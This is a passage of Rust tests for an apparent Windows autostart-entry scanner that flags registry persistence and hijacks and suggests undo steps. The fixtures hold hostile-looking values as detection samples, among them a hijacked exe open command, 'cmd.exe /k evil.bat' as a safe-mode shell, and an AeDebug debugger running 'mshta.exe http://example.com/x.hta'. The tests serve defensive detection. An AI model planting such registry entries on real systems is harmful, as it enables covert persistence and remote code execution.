        assert_eq!(module_path("file:///C:/Program%20Files/A/a.dll", Native, ".dll"), r"C:\Program Files\A\a.dll");
        assert_eq!(module_path("file://server/share/a.dll", Native, ".dll"), r"\\server\share\a.dll");
        assert_eq!(module_path(r"C:\x\saver", Native, ".scr"), r"C:\x\saver.scr");
        assert_eq!(module_path("%1", Native, ".exe"), "");
        assert_eq!(module_path("  ", Native, ".dll"), "");
    }

    #[test]
    fn commands() {
        let d = dirs();
        assert_eq!(split_command(r#""C:\Program Files\A\a.exe" -x "y""#), (r"C:\Program Files\A\a.exe", r#"-x "y""#));
        assert_eq!(split_command(r"C:\Program Files\A\a.EXE --flag"), (r"C:\Program Files\A\a.EXE", "--flag"));
        assert_eq!(split_command(r"C:\A\a.exe.config\b.exe /s"), (r"C:\A\a.exe.config\b.exe", "/s"));
        assert_eq!(split_command("autochk *"), ("autochk", "*"));
        assert_eq!(arguments(r#"/s "C:\a b\c.dll" /n"#), vec!["/s", r"C:\a b\c.dll", "/n"]);
        assert_eq!(command_file(r#""%1" %*"#, Native), "");
        assert_eq!(command_file(r"regsvr32.exe /s /n /i:U shell32.dll", Native), format!(r"{}\shell32.dll", d.system));
        assert_eq!(
            command_file(r#""C:\Windows\System32\rundll32.exe" "C:\Program Files\A\a.dll",Entry x"#, Native),
            r"C:\Program Files\A\a.dll"
        );
        assert_eq!(command_file(r"%SystemRoot%\system32\unregmp2.exe /FirstLogon", Wow), format!(r"{}\unregmp2.exe", d.wow));
        // Some Active Setup components of Windows only give arguments
        assert_eq!(command_file("/UserInstall", Native), "");
        assert_eq!(command_file("U", Native), "");
        assert_eq!(command_file("notepad", Native), format!(r"{}\notepad.exe", d.system));
        // regedit.exe is in the Windows folder
        assert_eq!(
            command_file(r#"regedit.exe "%1""#, Native).to_lowercase(),
            format!(r"{}\regedit.exe", d.windows).to_lowercase()
        );
    }

    #[test]
    fn com_classes_of_this_pc() {
        let d = dirs();
        let mut s = Scan::new();
        // "This PC": windows.storage.dll (shell32.dll before Windows 10)
        let c = s.class("{20d04fe0-3aea-1069-a2d8-08002b30309d}", Native, true).expect("This PC is registered");
        assert!(is_under(&c.file, &d.system), "{}", c.file);
        let w = s.class("{20D04FE0-3AEA-1069-A2D8-08002B30309D}", Wow, true).expect("This PC is registered for 32-bit programs");
        assert!(is_under(&w.file, &d.wow), "{}", w.file);
        assert_eq!(path_file_name(&c.file).to_lowercase(), path_file_name(&w.file).to_lowercase());
        // Looked up once per scan, whatever the case of the CLSID
        assert!(s.class("{20D04FE0-3AEA-1069-A2D8-08002B30309D}", Native, true).is_some());
        assert_eq!(s.classes.len(), 2);
        assert!(s.class("{00000000-0000-0000-0000-00000000BAD0}", Native, true).is_none());
        assert_eq!(s.classes.len(), 3);
        assert!(is_guid("{20d04fe0-3aea-1069-a2d8-08002b30309d}"));
        assert!(!is_guid("20d04fe0-3aea-1069-a2d8-08002b30309d"));
        assert!(!is_guid("{20d04fe0-3aea-1069-a2d8+08002b30309d}"));
        assert_eq!(progid_class("Shell.Application").as_deref(), Some("{13709620-C279-11CE-A49E-444553540000}"));
    }

    #[test]
    fn points_of_interest() {
        let d = dirs();
        let sys = |f: &str| format!(r"{}\{}", d.system, f);
        let open = |class: &str, cmd: &str| {
            let mut it = item(&format!(r"HKCU\Software\Classes\{}\shell\open\command", class), OPEN_COMMAND, &[("Command", cmd)]);
            it.set("File", command_file(cmd, Native));
            audit_reason(&it)
        };
        assert_eq!(open("exefile", r#""%1"  %*"#), Some(None));
        assert_eq!(open("exefile", r#"C:\Users\Public\x.exe "%1" %*"#), Some(Some(HIJACKED_COMMAND)));
        assert_eq!(open("scrfile", r#""%1" /S"#), Some(None));
        let hta = format!(r#"{}\mshta.exe "%1" {{1E460BD7-F1C3-4B2E-88BF-4E770A288AF5}}%U{{1E460BD7-F1C3-4B2E-88BF-4E770A288AF5}} %*"#, d.wow);
        assert_eq!(open("htafile", &hta), Some(None));
        assert_eq!(open("htafile", r#"C:\Users\Public\mshta.exe "%1""#), Some(Some(HIJACKED_COMMAND)));
        assert_eq!(open("VBSFile", r#""%SystemRoot%\System32\WScript.exe" "%1" %*"#), Some(None));
        assert_eq!(open("JSFile", r#"C:\Users\Public\WScript.exe "%1" %*"#), Some(Some(HIJACKED_COMMAND)));
        assert_eq!(open("regfile", r#"regedit.exe "%1""#), Some(None));
        assert_eq!(open("txtfile", r"%SystemRoot%\system32\NOTEPAD.EXE %1"), Some(None));
        assert_eq!(open("txtfile", r#""C:\Program Files\Editor\editor.exe" "%1""#), None);
        let assoc = |class: &str| audit_reason(&item(r"HKCU\Software\Classes\.exe", ASSOCIATION, &[("Class", class)]));
        assert_eq!(assoc("exefile"), Some(None));
        assert_eq!(assoc("evilfile"), Some(Some(HIJACKED_TYPE)));

        let winsock = |f: &str| audit_reason(&item(r"HKLM\x > y", WINSOCK_PROVIDER, &[("File", f)]));
        assert_eq!(winsock(&sys("mswsock.dll")), Some(None));
        assert_eq!(winsock(&format!(r"{}\mswsock.dll", d.wow)), Some(None));
        assert_eq!(winsock(r"C:\ProgramData\x\lsp.dll"), Some(Some(WINSOCK_REASON)));
        let saver = |f: &str| audit_reason(&item(r"HKCU\Control Panel\Desktop > SCRNSAVE.EXE", SCREEN_SAVER, &[("File", f)]));
        assert_eq!(saver(&sys("Mystify.scr")), Some(None));
        assert_eq!(saver(r"C:\Users\Public\x.scr"), Some(Some(SCREEN_SAVER_REASON)));
        let office_test = item(r"HKCU\Software\Microsoft\Office test\Special\Perf", OFFICE_TEST, &[]);
        assert_eq!(audit_reason(&office_test), Some(Some(OFFICE_TEST_REASON)));

        let com = |file: &str, windows: &str| {
            audit_reason(&item(r"HKCU\Software\Classes\CLSID\{X}", USER_COM, &[("File", file), ("Overrides", windows)]))
        };
        assert_eq!(com(r"C:\Users\Public\a.dll", &sys("a.dll")), Some(Some(COM_HIJACK_REASON)));
        // Switched off (empty InprocServer32), the same module, a Store app, not one of Windows
        assert_eq!(com("", &sys("a.dll")), Some(None));
        assert_eq!(com(&sys("A.DLL"), &sys("a.dll")), Some(None));
        if let Some(pf) = d.program_files.first() {
            assert_eq!(com(&format!(r"{}\WindowsApps\P\a.exe", pf), &sys("mspaint.exe")), Some(None));
        }
        assert_eq!(com(r"C:\Users\Public\a.dll", r"C:\Vendor\a.dll"), Some(None));

        let setup = |cmd: &str, file: &str| {
            audit_reason(&item(r"HKLM\x\{Y} > StubPath", ACTIVE_SETUP, &[("Command", cmd), ("File", file)]))
        };
        let public = r"C:\Users\Public\Downloads\a.exe";
        assert_eq!(setup(public, public), Some(Some(ACTIVE_SETUP_REASON)));
        assert_eq!(setup(r"%SystemRoot%\system32\unregmp2.exe /FirstLogon", &sys("unregmp2.exe")), None);
        let safe = |cmd: &str| {
            let mut it = item(r"HKLM\SYSTEM\CurrentControlSet\Control\SafeBoot > AlternateShell", SAFE_MODE_SHELL, &[("Command", cmd)]);
            it.set("File", command_file(cmd, Native));
            audit_reason(&it)
        };
        assert_eq!(safe("cmd.exe"), Some(None));
        assert_eq!(safe("cmd.exe /k evil.bat"), Some(Some(SAFE_MODE_REASON)));
        assert_eq!(audit_reason(&item(r"HKLM\x > y", KNOWN_DLL, &[("File", sys("a.dll").as_str())])), None);
        assert_eq!(audit_reason(&SysItem::new("startup", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run > x")), None);

        // Through the rules of the security check
        let check = |it: &SysItem| crate::rules::audit_reason(&crate::compare::sys_change(it, ChangeKind::Added));
        let mut hta = item(r"HKLM\SOFTWARE\Classes\htafile\shell\open\command", OPEN_COMMAND, &[]);
        hta.set("Command", format!(r#"{}\mshta.exe "%1" %*"#, d.wow));
        hta.set("File", format!(r"{}\mshta.exe", d.wow));
        assert_eq!(check(&hta), None, "the command of Windows starts mshta, which is not suspicious here");
        let mut debugger = item(r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\AeDebug > Debugger", DEBUGGER, &[]);
        debugger.set("Command", "mshta.exe http://example.com/x.hta");
        assert!(check(&debugger).is_some_and(|r| r.contains("mshta")));
        let mut lsp = item(r"HKLM\x > y", WINSOCK_PROVIDER, &[("File", r"C:\ProgramData\x\lsp.dll")]);
        assert_eq!(check(&lsp), Some(WINSOCK_REASON));
        lsp.set("File", sys("mswsock.dll"));
        assert_eq!(check(&lsp), None);
    }

    #[test]
    fn undo_actions() {
        let action = |key: &str, kind: &str| match undo_action(&item(key, kind, &[])) {
            Some(UndoAction::Value(k, v)) => format!("value {} | {}", k, v),
            Some(UndoAction::Key(k)) => format!("key {}", k),
            Some(UndoAction::Manual(m)) => format!("manual {}", m),
            None => "none".into(),
        };
        assert_eq!(
            action(r"HKLM\SOFTWARE\Microsoft\Active Setup\Installed Components\{X} > StubPath", ACTIVE_SETUP),
            r"value HKLM\SOFTWARE\Microsoft\Active Setup\Installed Components\{X} | StubPath"
        );
        assert_eq!(action(r"HKCU\Software\Classes\CLSID\{X}", USER_COM), r"key HKCU\Software\Classes\CLSID\{X}");
        assert_eq!(
            action(r"HKCU\Software\Classes\exefile\shell\open\command", OPEN_COMMAND),
            r"key HKCU\Software\Classes\exefile\shell\open\command"
        );
        assert!(action(r"HKLM\SOFTWARE\Classes\exefile\shell\open\command", OPEN_COMMAND).starts_with("manual "));
        assert!(action(r"HKLM\x\Catalog_Entries64 > MSAFD", WINSOCK_PROVIDER).contains("netsh winsock reset"));
        let lsa = action(r"HKLM\SYSTEM\CurrentControlSet\Control\Lsa\OSConfig > Security Packages > evil", LSA_SECURITY);
        assert!(
            lsa.starts_with(
                r"manual Autostart entry HKLM\SYSTEM\CurrentControlSet\Control\Lsa\OSConfig > Security Packages > evil (LSA security package) was added"
            ),
            "{}",
            lsa
        );
        // A key-style kind given a value, a value-style kind given a list entry: by hand
        assert!(action(r"HKLM\x > y", BHO).starts_with("manual "));
        assert!(action(r"HKLM\x > y > z", CODEC).starts_with("manual "));
        let wow = entry(r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows NT\CurrentVersion\Drivers32 > msacm.x", CODEC, Wow);
        assert!(matches!(undo_action(&wow), Some(UndoAction::Value(_, v)) if v == "msacm.x"));
        assert!(undo_action(&SysItem::new("startup", r"HKLM\x > y")).is_none());
        // The signature check skips the files of Store app packages
        let file = |f: &str| module_file(&item(r"HKCU\Software\Classes\CLSID\{X}", USER_COM, &[("File", f)]));
        assert_eq!(file(r"C:\Users\Public\a.dll"), Some(Some(r"C:\Users\Public\a.dll".to_string())));
        if let Some(pf) = dirs().program_files.first() {
            assert_eq!(file(&format!(r"{}\WindowsApps\Microsoft.Paint_1_x64__8wekyb3d8bbwe\PaintApp\mspaint.exe", pf)), Some(None));
            assert_eq!(file(&format!(r"{}\WindowsAppsX\a.exe", pf)), Some(Some(format!(r"{}\WindowsAppsX\a.exe", pf))));
        }
        assert_eq!(module_file(&SysItem::new("startup", r"HKLM\x > y")), None);
        // Every kind has its way
        for kind in ALL_KINDS {
            assert!(UNDO.iter().any(|u| u.0 == *kind), "{}", kind);
        }
    }

    const ALL_KINDS: &[&str] = &[
        ACTIVE_SETUP,
        SHELL_SERVICE_OBJECT,
        DELAY_LOAD,
        ICON_OVERLAY,
        EXECUTE_HOOK,
        TASK_SCHEDULER,
        BHO,
        CONTEXT_MENU,
        PROPERTY_SHEET,
        COPY_HOOK,
        DRAG_DROP,
        USER_COM,
        WINSOCK_PROVIDER,
        WINSOCK_NAMESPACE,
        PRINT_MONITOR,
        PRINT_PROVIDER,
        PRINT_PROCESSOR,
        NETSH_HELPER,
        NETWORK_PROVIDER,
        TIME_PROVIDER,
        CREDENTIAL_PROVIDER,
        CREDENTIAL_FILTER,
        PLAP_PROVIDER,
        AMSI_PROVIDER,
        GP_EXTENSION,
        WINLOGON_NOTIFY,
        WINLOGON_PROGRAM,
        KNOWN_DLL,
        BOOT_PROGRAM,
        LSA_SECURITY,
        SECURITY_PROVIDER,
        OFFICE_ADDIN,
        OFFICE_TEST,
        OPEN_COMMAND,
        ASSOCIATION,
        DEBUGGER,
        ERROR_MODULE,
        SCREEN_SAVER,
        LOGON_SCRIPT,
        RDP_PROGRAM,
        SAFE_MODE_SHELL,
        SETUP_PROGRAM,
        BOOT_VERIFICATION,
        POLICY_SHELL,
        CODEC,
        FONT_DRIVER,
        INSTALL_MODE_RUN,
        RUN_ONCE_EX,
    ];

    #[test]
    fn older_snapshots_leave_the_new_locations_out() {
        let mut run = SysItem::new("startup", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run > A");
        run.set("Command", "a.exe");
        let new = item(r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\ShellServiceObjects\{X}", SHELL_SERVICE_OBJECT, &[]);
        let mut service = SysItem::new("services", "S");
        service.set(LOCATION, "not an autostart entry");
        let snapshot_22 = vec![run.clone(), service.clone()];
        let snapshot_23 = vec![run.clone(), new.clone(), service.clone()];

        let (mut a, mut b) = (snapshot_22.clone(), snapshot_23.clone());
        assert!(!crate::compare::diff_system(&a, &b).is_empty());
        assert_eq!(drop_new_locations("2.2.0", &mut a, &mut b), Some(LEFT_OUT));
        assert!(crate::compare::diff_system(&a, &b).is_empty());
        assert_eq!(b, vec![run.clone(), service.clone()], "only the new kinds of autostart entries are left out");

        // Both recorded them: compared
        for v in ["2.3.0", "2.3.1", "2.10.0", "3.0"] {
            let (mut a, mut b) = (snapshot_23.clone(), snapshot_23.clone());
            b.retain(|i| i.key != new.key);
            assert_eq!(drop_new_locations(v, &mut a, &mut b), None, "{}", v);
            assert_eq!(crate::compare::diff_system(&a, &b).len(), 1, "{}", v);
        }
        // Nothing to leave out: no warning
        let (mut a, mut b) = (snapshot_22.clone(), snapshot_22.clone());
        assert_eq!(drop_new_locations("2.1.0", &mut a, &mut b), None);
        assert_eq!(drop_new_locations("", &mut a, &mut vec![new]), Some(LEFT_OUT));
    }

    #[test]
    fn reads_this_pc() {
        let t = Instant::now();
        let items = scan();
        let first = t.elapsed();
        let t = Instant::now();
        let again = scan();
        let second = t.elapsed();
        assert!(!items.is_empty());
        let mut counts: BTreeMap<&str, usize> = BTreeMap::new();
        let mut keys = HashSet::new();
        for it in &items {
            assert_eq!(it.category, "startup");
            let location = it.get(LOCATION).expect("every entry names its location");
            *counts.entry(location).or_default() += 1;
            assert!(keys.insert(it.key.to_uppercase()), "two entries with the key {}", it.key);
            assert!(it.key.starts_with(r"HKLM\") || it.key.starts_with(r"HKCU\"), "{}", it.key);
            // The module the signature check looks at
            let checked = module_file(it).expect("an entry of these locations");
            assert_eq!(crate::undo::extract_exe(it), checked);
            assert!(checked.is_none() || checked.as_deref() == it.get("File"));
            if let Some(f) = it.get("File") {
                let b = f.as_bytes();
                assert!((b.len() > 3 && b[1] == b':' && b[2] == b'\\') || f.starts_with(r"\\"), "{}: {}", it.key, f);
            }
            assert!(undo_action(it).is_some());
        }
        // Stable from one scan to the next
        assert!(crate::compare::diff_system(&items, &again).is_empty());
        // Windows always has these
        for kind in [KNOWN_DLL, WINSOCK_PROVIDER, WINSOCK_NAMESPACE, CREDENTIAL_PROVIDER, NETSH_HELPER, PRINT_MONITOR] {
            assert!(counts.contains_key(kind), "{}", kind);
        }
        // None of them collides with the other autostart entries
        let all = crate::scan::system::scan_categories(&["startup"], &ScanProgress::new());
        assert_eq!(all.iter().filter(|i| i.get(LOCATION).is_some()).count(), items.len());
        println!("{} entries ({} autostart entries in all); scans {:.2?} then {:.2?}", items.len(), all.len(), first, second);
        for (k, n) in counts {
            println!("  {:>4}  {}", n, k);
        }
    }

    #[test]
    fn startup_scan_time() {
        let mut times = Vec::new();
        let mut n = 0;
        for _ in 0..7 {
            let t = Instant::now();
            n = crate::scan::system::scan_categories(&["startup"], &ScanProgress::new()).len();
            times.push(t.elapsed());
        }
        println!("{} startup items; first scan {:.2?}; later scans {:.2?}", n, times[0], &times[1..]);
    }
}
